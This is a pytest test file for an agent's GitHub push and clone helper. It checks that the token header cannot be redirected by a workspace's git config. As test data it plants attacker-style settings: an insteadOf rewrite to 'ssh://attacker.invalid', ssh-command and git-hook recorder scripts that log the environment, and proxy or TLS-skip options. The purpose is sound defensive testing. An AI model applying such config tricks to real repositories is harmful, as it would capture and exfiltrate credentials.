"""
tests/test_git_token_isolation.py
The GitHub credential reaches only the remote it is meant for (agent/github.py).

clone, ls-remote and push carry the token, as an Authorization header in their
environment (_auth_env). With the sandbox off, the repository's tests run on
the worker as the worker's own user and can write the workspace's .git/config
like any other file. ls-remote and push used to run inside the workspace, so
that config could steer them, header and all: rewrite the remote URL to an ssh
command it names, or to a local repository whose hooks then run with the
header in their environment, or set proxy and TLS options for the host. They
now run in a fresh bare repository made for the push, and every command that
carries the header may use only its URL's own transport (GIT_ALLOW_PROTOCOL).

Offline: local repositories stand in for GitHub, and an https URL points at a
loopback port where nothing listens. Every token is a dummy string.
"""

from __future__ import annotations

import base64
import os
import shutil
import socket
import stat
import subprocess
from pathlib import Path

import pytest

import agent.github as gh

pytestmark = pytest.mark.skipif(shutil.which("git") is None, reason="needs git")

TOKEN = "dummy-token-isolation-0001"
B64 = base64.b64encode(f"x-access-token:{TOKEN}".encode()).decode()
REPO = "octo/demo"
BRANCH = "agent/issue-1"
REF = f"refs/heads/{BRANCH}"

_run = subprocess.run   # the real one, for setup and for spies to delegate to


# ── helpers ──────────────────────────────────────────────────────────────────

@pytest.fixture
def host(tmp_path, monkeypatch):
    """No git, proxy or GitHub settings from the environment, and a private
    HOME. GIT_ALLOW_PROTOCOL is unset too: the code must restrict transports
    itself."""
    for name in list(os.environ):
        if (name.startswith("GIT_") or name.lower().endswith("_proxy")
                or name in ("GITHUB_TOKEN", "GITHUB_API_URL")):
            monkeypatch.delenv(name)
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    return home


def _git(*args, check: bool = True) -> str:
    """The tests' own git, for setup and inspection: no host config."""
    env = {**os.environ, "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": os.devnull}
    proc = _run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid",
                 "-c", "init.defaultBranch=main", "-c", "protocol.file.allow=always",
                 *map(str, args)], env=env, capture_output=True, text=True)
    if check and proc.returncode != 0:
        raise AssertionError(f"git {args}: {proc.stderr}")
    return proc.stdout.strip()


def _tip(bare: Path, ref: str = REF) -> str:
    return _git("--git-dir", bare, "rev-parse", "--verify", "-q", ref, check=False)


def _head(ws: Path) -> str:
    return _git("-C", ws, "rev-parse", "HEAD")


def _recorder(path: Path, marker: Path, exit_code: int = 0) -> Path:
    """An executable that appends its environment and arguments to `marker`."""
    path.write_text(f"#!/bin/sh\nenv >> '{marker}'\necho \"args: $*\" >> '{marker}'\n"
                    f"exit {exit_code}\n")
    path.chmod(0o755)
    return path


def _attempt(call):
    """Run `call`; return the GitHubError it raised, or None."""
    try:
        call()
    except gh.GitHubError as e:
        return e
    return None


def _ran(marker: Path) -> str:
    return marker.read_text() if marker.exists() else ""


@pytest.fixture
def remote(host, tmp_path, monkeypatch):
    """A bare repository standing in for GitHub, whose main holds three
    commits (so a depth-1 clone of it is shallow), at the URL the code
    builds for octo/demo."""
    bare, seed = tmp_path / "remote.git", tmp_path / "seed"
    _git("init", "-q", "--bare", bare)
    _git("init", "-q", seed)
    for n in range(3):
        (seed / "app.py").write_text(f"x = {n}\n")
        _git("-C", seed, "add", "-A")
        _git("-C", seed, "commit", "-qm", f"commit {n}")
    _git("-C", seed, "push", "-q", bare, "HEAD:refs/heads/main")
    monkeypatch.setattr(gh, "_remote_url", lambda repo: bare.as_uri())
    return bare


def _committed_workspace(tmp_path: Path, name: str = "ws", depth: int = 1) -> Path:
    """What a run leaves before submit_changes pushes: a clone with the
    agent's commit on its branch."""
    ws = gh.clone(REPO, tmp_path / name, token=TOKEN, depth=depth)
    gh.create_branch(ws, BRANCH)
    (ws / "app.py").write_text(f"x = '{name}'\n")
    assert gh.commit_all(ws, f"fix from {name}")
    return ws


@pytest.fixture
def dead_https_url(host, monkeypatch):
    """An https URL on a loopback port that refuses connections: the port
    is bound but never listened on, so nothing else can take it."""
    sock = socket.socket()
    sock.bind(("127.0.0.1", 0))
    url = f"https://127.0.0.1:{sock.getsockname()[1]}/octo/demo.git"
    monkeypatch.setattr(gh, "_remote_url", lambda repo: url)
    yield url
    sock.close()


def _local_commit(ws: Path) -> Path:
    """A repository with a commit on the agent branch, made without a clone
    (there is no reachable remote to clone from)."""
    _git("init", "-q", ws)
    gh.configure_identity(ws)
    (ws / "app.py").write_text("x = 1\n")
    gh.commit_all(ws, "base")
    gh.create_branch(ws, BRANCH)
    (ws / "app.py").write_text("x = 2\n")
    gh.commit_all(ws, "fix")
    return ws


# ═════════════════════════════════════════════════════════════════════════════
# The workspace's own config no longer reaches ls-remote and push
# ═════════════════════════════════════════════════════════════════════════════

@pytest.mark.parametrize("rewrite", ["insteadOf", "pushInsteadOf"])
def test_an_ssh_command_in_the_workspace_config_never_runs(rewrite, remote, tmp_path):
    """insteadOf reached ls-remote, pushInsteadOf the push itself: either
    one ran the configured ssh command with the header in its environment."""
    ws = _committed_workspace(tmp_path)
    marker = tmp_path / "ssh.log"
    _git("-C", ws, "config", "core.sshCommand",
         _recorder(tmp_path / "fake-ssh", marker, exit_code=1))
    _git("-C", ws, "config", f"url.ssh://attacker.invalid/x.{rewrite}", remote.as_uri())

    error = _attempt(lambda: gh.push(ws, BRANCH, repo=REPO, token=TOKEN))

    assert _ran(marker) == "", "a repo-configured ssh command ran with the token header"
    assert error is None
    assert _tip(remote) == _head(ws)                     # it went where it should


def test_a_rewrite_to_a_planted_local_repository_never_gets_the_header(
        dead_https_url, tmp_path):
    """url.file://<planted>.insteadOf sent the push to a local repository
    whose receive-pack hooks ran with the header in their environment, and
    the push reported success."""
    ws = _local_commit(tmp_path / "ws")
    planted, marker = tmp_path / "planted.git", tmp_path / "hooks.log"
    _git("init", "-q", "--bare", planted)
    for hook in ("pre-receive", "update", "post-receive", "reference-transaction"):
        _recorder(planted / "hooks" / hook, marker)
    _git("-C", ws, "config", f"url.{planted.as_uri()}.insteadOf", dead_https_url)
    _git("-C", ws, "config", "protocol.file.allow", "always")

    error = _attempt(lambda: gh.push(ws, BRANCH, repo=REPO, token=TOKEN))

    assert _ran(marker) == "", "a planted repository's hooks ran during the push"
    assert _tip(planted) == ""                           # nothing was pushed there
    assert isinstance(error, gh.GitHubError)             # the real URL was tried: refused
    assert TOKEN not in str(error) and B64 not in str(error)


def test_http_settings_in_the_workspace_config_do_not_apply(remote, tmp_path, monkeypatch):
    """Proxy and TLS settings for the GitHub URL in the workspace's config
    allow a man in the middle of an https push. What matters is whether
    they are visible where ls-remote and push run (the push here goes to
    the local stand-in, which uses no http settings at all)."""
    ws = _committed_workspace(tmp_path)
    url = "https://github.com/octo/demo.git"             # the push URL in production
    planted = {"http.sslverify": (f"http.{url}.sslVerify", "false"),
               "http.curloptresolve": ("http.curloptResolve", "github.com:443:127.0.0.1"),
               "http.sslcainfo": ("http.sslCAInfo", str(ws / "planted-ca.pem")),
               "http.proxy": (f"http.{url}.proxy", "http://127.0.0.1:9")}
    for key, value in planted.values():
        _git("-C", ws, "config", key, value)
    seen: dict[str, dict[str, str]] = {}

    def spy(cmd, *a, **kw):
        op = next((o for o in ("ls-remote", "push") if o in cmd), None)
        if cmd[:1] == ["git"] and op:
            where = cmd[cmd.index("-C") + 1]
            seen[op] = {key: _run(["git", "-C", where, "config", "--get-urlmatch", key, url],
                                  env=kw.get("env"), capture_output=True, text=True).stdout.strip()
                        for key in planted}
        return _run(cmd, *a, **kw)

    monkeypatch.setattr(subprocess, "run", spy)
    gh.push(ws, BRANCH, repo=REPO, token=TOKEN)
    monkeypatch.setattr(subprocess, "run", _run)

    assert set(seen) == {"ls-remote", "push"}
    for op, effective in seen.items():
        assert effective == {key: "" for key in planted}, op


# ═════════════════════════════════════════════════════════════════════════════
# Only the URL's own transport
# ═════════════════════════════════════════════════════════════════════════════

@pytest.mark.parametrize("url, protocol", [
    ("https://github.com/octo/demo.git", "https"),
    ("http://127.0.0.1:8080/demo.git", "http"),
    ("file:///srv/git/demo.git", "file"),
    ("/srv/git/demo.git", "file"),                       # a plain path is the file transport
])
def test_the_auth_environment_allows_only_the_urls_own_transport(host, url, protocol):
    env = gh._auth_env(url, TOKEN)
    assert env["GIT_ALLOW_PROTOCOL"] == protocol
    assert gh._auth_env(url, None) is None               # no token: nothing added


@pytest.mark.parametrize("target", ["ssh", "file"])
def test_clone_refuses_a_rewrite_to_another_transport(target, dead_https_url, tmp_path,
                                                      monkeypatch):
    """GIT_ALLOW_PROTOCOL overrides protocol.<name>.allow and applies after
    any rewrite. clone has no repository config to read, so the rewrite
    comes from the environment here: config the command does read."""
    marker = tmp_path / "ssh.log"
    if target == "ssh":
        planted = "ssh://attacker.invalid/x"
        entries = [("core.sshCommand", str(_recorder(tmp_path / "fake-ssh", marker, 1)))]
    else:
        source = tmp_path / "planted.git"
        _git("init", "-q", "--bare", source)
        _git("-C", _local_commit(tmp_path / "seed"), "push", "-q", source, "HEAD:refs/heads/main")
        planted, entries = source.as_uri(), []
    entries += [(f"url.{planted}.insteadOf", dead_https_url),
                (f"protocol.{target}.allow", "always")]
    monkeypatch.setenv("GIT_CONFIG_COUNT", str(len(entries)))
    for i, (key, value) in enumerate(entries):
        monkeypatch.setenv(f"GIT_CONFIG_KEY_{i}", key)
        monkeypatch.setenv(f"GIT_CONFIG_VALUE_{i}", value)

    error = _attempt(lambda: gh.clone(REPO, tmp_path / "ws", token=TOKEN))

    assert _ran(marker) == "", "a configured ssh command ran with the token header"
    assert error is not None and f"transport '{target}' not allowed" in str(error)


def test_the_private_push_repository_cannot_be_redirected_either(dead_https_url, tmp_path,
                                                                 monkeypatch):
    """Were the push repository's config written while the push runs (only
    a process of the worker's own user still running could), a rewrite to
    another transport is still refused."""
    ws = _local_commit(tmp_path / "ws")
    planted, marker = tmp_path / "planted.git", tmp_path / "hooks.log"
    _git("init", "-q", "--bare", planted)
    _recorder(planted / "hooks" / "pre-receive", marker)
    real_git = gh._git

    def git_then_plant(workspace, *args, **kw):
        proc = real_git(workspace, *args, **kw)
        if args[:1] == ("fetch",):                       # the push repository now exists
            _git("--git-dir", workspace, "config",
                 f"url.{planted.as_uri()}.insteadOf", dead_https_url)
        return proc

    monkeypatch.setattr(gh, "_git", git_then_plant)
    error = _attempt(lambda: gh.push(ws, BRANCH, repo=REPO, token=TOKEN))

    assert isinstance(error, gh.GitHubError) and "transport 'file' not allowed" in str(error)
    assert _ran(marker) == "" and _tip(planted) == ""


# ═════════════════════════════════════════════════════════════════════════════
# The push repository
# ═════════════════════════════════════════════════════════════════════════════

def test_push_runs_from_a_private_bare_repository_removed_afterwards(remote, tmp_path,
                                                                    monkeypatch):
    ws = _committed_workspace(tmp_path)
    seen: list[dict] = []

    def spy(cmd, *a, **kw):
        if cmd[:1] == ["git"]:
            env = kw.get("env") or {}
            op = next((o for o in ("fetch", "ls-remote", "push") if o in cmd), None)
            if op:
                git_dir = Path(env.get("GIT_DIR") or cmd[cmd.index("-C") + 1])
                on_disk = b"".join(p.read_bytes() for p in git_dir.rglob("*") if p.is_file())
                seen.append({
                    "op": op, "git_dir": git_dir, "cwd": Path(cmd[cmd.index("-C") + 1]),
                    "mode": stat.S_IMODE(git_dir.parent.stat().st_mode),
                    "entries": sorted(p.name for p in git_dir.iterdir()),
                    "bare": (git_dir / "HEAD").is_file() and not (git_dir / ".git").exists(),
                    "header": B64 in "\n".join(env.values()),
                    "protocol": env.get("GIT_ALLOW_PROTOCOL"),
                    "token_on_disk": TOKEN.encode() in on_disk or B64.encode() in on_disk,
                })
        return _run(cmd, *a, **kw)

    monkeypatch.setattr(subprocess, "run", spy)
    gh.push(ws, BRANCH, repo=REPO, token=TOKEN)
    monkeypatch.setattr(subprocess, "run", _run)

    assert [s["op"] for s in seen] == ["fetch", "ls-remote", "push"]
    assert len({s["git_dir"] for s in seen}) == 1        # one repository for all three
    for s in seen:
        assert s["cwd"] == s["git_dir"] and not s["git_dir"].is_relative_to(ws), s
        assert s["bare"] and s["mode"] == 0o700, s
        assert "hooks" not in s["entries"], s            # no template: no hook files
        assert not s["token_on_disk"], s
        assert not s["git_dir"].exists(), s              # removed once the push is done
    fetch, ls_remote, push = seen
    assert not fetch["header"] and fetch["protocol"] == "file"   # the copy carries no secret
    assert ls_remote["header"] and push["header"]
    assert ls_remote["protocol"] == push["protocol"] == "file"   # the URL's own: file://
    assert _tip(remote) == _head(ws)


def test_the_push_repository_is_removed_when_the_push_fails(remote, tmp_path, monkeypatch):
    ws = _committed_workspace(tmp_path)
    made: list[Path] = []
    real_git = gh._git

    def git_failing_push(workspace, *args, **kw):
        if args[:1] == ("push",):
            made.append(Path(workspace))
            raise gh.GitHubError("git push failed (exit 1): simulated")
        return real_git(workspace, *args, **kw)

    monkeypatch.setattr(gh, "_git", git_failing_push)
    with pytest.raises(gh.GitHubError, match="simulated"):
        gh.push(ws, BRANCH, repo=REPO, token=TOKEN)
    assert made and not made[0].exists() and not made[0].parent.exists()


@pytest.mark.parametrize("depth", [1, 0], ids=["shallow", "full"])
def test_a_first_push_and_a_rerun_that_replaces_the_branch(depth, remote, tmp_path):
    """clone() makes a depth-1 clone: the push repository must take the
    shallow boundary along, for a first push and for a re-run whose commit
    replaces the earlier run's under the explicit lease."""
    for n in (1, 2):
        ws = _committed_workspace(tmp_path, f"run{n}", depth=depth)
        assert (ws / ".git" / "shallow").exists() == (depth == 1)
        gh.push(ws, BRANCH, repo=REPO, token=TOKEN)
        assert _tip(remote) == _head(ws)
    # Run 2's commit sits on main, not on run 1's commit, and the remote
    # keeps its full history.
    assert _git("--git-dir", remote, "rev-parse", f"{REF}^") == _tip(remote, "refs/heads/main")
    assert _git("--git-dir", remote, "rev-list", "--count", REF) == "4"
    assert not (remote / "shallow").exists()


def test_push_of_a_branch_the_workspace_lacks_fails_before_any_token_command(
        remote, tmp_path, monkeypatch):
    ws = _committed_workspace(tmp_path)
    ops: list[str] = []

    def spy(cmd, *a, **kw):
        ops.extend(o for o in ("ls-remote", "push") if o in cmd)
        return _run(cmd, *a, **kw)

    monkeypatch.setattr(subprocess, "run", spy)
    with pytest.raises(gh.GitHubError):
        gh.push(ws, "agent/no-such-branch", repo=REPO, token=TOKEN)
    assert ops == []
